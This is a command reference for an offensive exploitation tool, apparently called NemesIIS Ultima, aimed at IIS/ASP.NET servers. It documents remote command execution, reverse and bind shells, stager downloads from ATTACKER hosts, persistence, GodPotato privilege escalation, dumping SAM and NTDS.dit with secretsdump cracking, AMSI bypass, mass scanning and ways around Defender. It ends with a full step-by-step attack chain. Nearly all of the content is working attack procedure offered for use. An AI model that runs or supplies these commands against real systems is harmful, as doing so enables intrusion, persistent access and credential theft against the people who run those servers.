# Full Usage Guide

Complete command reference for NemesIIS Ultima.

---

## Global options

| Flag | Effect |
|---|---|
| `-t, --target URL` | Target URL (required) |
| `--timeout N` | Socket timeout, default 15s |
| `--proxy URL` | HTTP CONNECT or SOCKS5 tunnel |
| `--tor` | Shorthand for `socks5://127.0.0.1:9050` |
| `--verify-tls` | Enforce cert validation |
| `--user-agent STR` | Override User-Agent |
| `--base-path /app` | Virtual directory |
| `--technique auto\|universal\|page-cookieless\|page` | Force technique |
| `--winsxs NAME` | Pin a specific WinSxS directory |
| `--winsxs-file PATH` | Load candidates from a file |
| `--short-names` | Use 8.3 short names |
| `--page /x.aspx` | Webroot page for page techniques |
| `--page-path PATH` | Full path (skips enumeration) |
| `--dots N` | `...` count, default 8 |
| `--max-segment N` | Client-side segment limit, default 4096 |
| `--nonce HEX` | Pin the 8-hex nonce |
| `--read-retries N` | Readback retry count, default 5 |
| `--shell-type cmd\|ps` | Shell mode for exec/shell |
| `--temp-dir PATH` | Temp directory on target |
| `--am-si` | AMSI bypass preamble |
| `--dry-run` | Print requests, send nothing |
| `--verbose` | Dump response details |
| `--no-cleanup` | Keep temp files |
| `--jitter N` | Random delay between requests |

---

## Subcommands

### check

Detect only. Walks the WinSxS table, looks for the RCE marker.

```bash
python3 nemesiis_ultima.py check -t http://TARGET

exec

Run one command.
bash

python3 nemesiis_ultima.py exec -t http://TARGET -c "whoami /all"
python3 nemesiis_ultima.py exec -t http://TARGET --shell-type ps -c "Get-Process"

shell

Interactive loop. cwd tracked across commands.
bash

python3 nemesiis_ultima.py shell -t http://TARGET
python3 nemesiis_ultima.py shell -t http://TARGET --shell-type ps

run

Upload + execute a binary. Auto-detects method from extension.
bash

python3 nemesiis_ultima.py run -t http://TARGET -f loader.exe
python3 nemesiis_ultima.py run -t http://TARGET -f loader.exe --method wmi-ps
python3 nemesiis_ultima.py run -t http://TARGET -f loader.exe --method schtasks
python3 nemesiis_ultima.py run -t http://TARGET -f stager.bin --method shellcode \
    --stager-url http://ATTACKER:9090/stager.bin
python3 nemesiis_ultima.py run -t http://TARGET -f stager.bin --method shellcode
python3 nemesiis_ultima.py run -t http://TARGET -f stager.bin \
    --method shellcode-direct --stager-url http://ATTACKER:9090/stager.bin
python3 nemesiis_ultima.py run -t http://TARGET -f stager.bin \
    --method shellcode --stager-url http://ATTACKER:9090/stager.bin --debug-loader

rev

Reverse shell.
bash

python3 nemesiis_ultima.py rev -t http://TARGET -L ATTACKER_IP -P 20099
python3 nemesiis_ultima.py rev -t http://TARGET -L auto -P 20099

bind

Target listens, you connect.
bash

python3 nemesiis_ultima.py bind -t http://TARGET -P 4444

recon

One-shot host enumeration.
bash

python3 nemesiis_ultima.py recon -t http://TARGET
python3 nemesiis_ultima.py recon -t http://TARGET --shell-type ps

upload

Chunked upload via headers.
bash

python3 nemesiis_ultima.py upload -t http://TARGET -f ./file -p "C:\Windows\Temp\file"

download

Base64 download.
bash

python3 nemesiis_ultima.py download -t http://TARGET -p "C:\path\file" -f ./local

persist
bash

python3 nemesiis_ultima.py persist -t http://TARGET -L ATTACKER_IP -P 20099 --method schtasks
python3 nemesiis_ultima.py persist -t http://TARGET -L ATTACKER_IP -P 20099 --method reg
python3 nemesiis_ultima.py persist -t http://TARGET -L ATTACKER_IP -P 20099 --method minute

escalate

Privilege escalation via GodPotato / SweetPotato.
bash

python3 nemesiis_ultima.py escalate -t http://TARGET --potato GodPotato.exe \
    --rev-lhost ATTACKER_IP --rev-lport 20099
python3 nemesiis_ultima.py escalate -t http://TARGET --potato GodPotato.exe -c "whoami"

Get GodPotato: https://github.com/BeichenDream/GodPotato/releases
loot

Dump SAM / SYSTEM / SECURITY / NTDS.dit. Needs SYSTEM.
bash

python3 nemesiis_ultima.py loot -t http://TARGET

Crack:
bash

secretsdump.py -sam loot_sam.hiv -system loot_system.hiv -security loot_security.hiv LOCAL
secretsdump.py -ntds "loot_Active Directory_ntds.dit" -system loot_registry_SYSTEM LOCAL

audit

Patch level from error page. No exploit sent.
bash

python3 nemesiis_ultima.py audit -t http://TARGET

scan

Mass scan.
bash

python3 nemesiis_ultima.py scan -f hosts.txt --workers 30 --output hits.json

Full attack chain example
bash

# 1. Confirm
python3 nemesiis_ultima.py check -t http://192.168.100.60

# 2. Baseline
python3 nemesiis_ultima.py exec -t http://192.168.100.60 -c "whoami"

# 3. Recon
python3 nemesiis_ultima.py recon -t http://192.168.100.60 | tee recon.txt

# 4. Check privileges
python3 nemesiis_ultima.py exec -t http://192.168.100.60 -c "whoami /priv"

# 5. Escalate
python3 nemesiis_ultima.py escalate -t http://192.168.100.60 \
    --potato GodPotato.exe --rev-lhost 192.168.100.12 --rev-lport 20099

# 6. Persist
python3 nemesiis_ultima.py persist -t http://192.168.100.60 \
    -L 192.168.100.12 -P 20099 --method schtasks

# 7. Loot
python3 nemesiis_ultima.py loot -t http://192.168.100.60

# 8. Crack
secretsdump.py -ntds "loot_Active Directory_ntds.dit" -system loot_registry_SYSTEM LOCAL

Troubleshooting
"400 Bad Request - Invalid URL"

Query string > ASP.NET's maxQueryStringLength (2048 bytes). The tool warns at 1800 chars. Large payloads upload as .ps1 and run via -File "path" — this keeps the query string short.
"500 Internal Server Error" after marker fires

Expected. The injected code runs, then ASP.NET raises the leading .. exception. The code already executed.
"no debug log"

Inner PowerShell never started. Check:
bash

python3 nemesiis_ultima.py exec -t http://TARGET -c "dir C:\Windows\Temp\sc_*"
python3 nemesiis_ultima.py exec -t http://TARGET -c "tasklist | findstr powershell"

"WMI return value non-zero"

Apppool lacks Win32_Process.Create rights. Escalate first:
bash

python3 nemesiis_ultima.py escalate -t http://TARGET --potato GodPotato.exe -c "whoami"

"no callback from potato"

Defender blocked it. Check:
bash

python3 nemesiis_ultima.py exec -t http://TARGET --shell-type ps \
    -c "Get-WinEvent -LogName 'Microsoft-Windows-Windows Defender/Operational' -MaxEvents 5 | Format-Table TimeCreated,Id,Message -AutoSize -Wrap"

Try SweetPotato.exe or SharpEfsPotato.exe (different hashes).
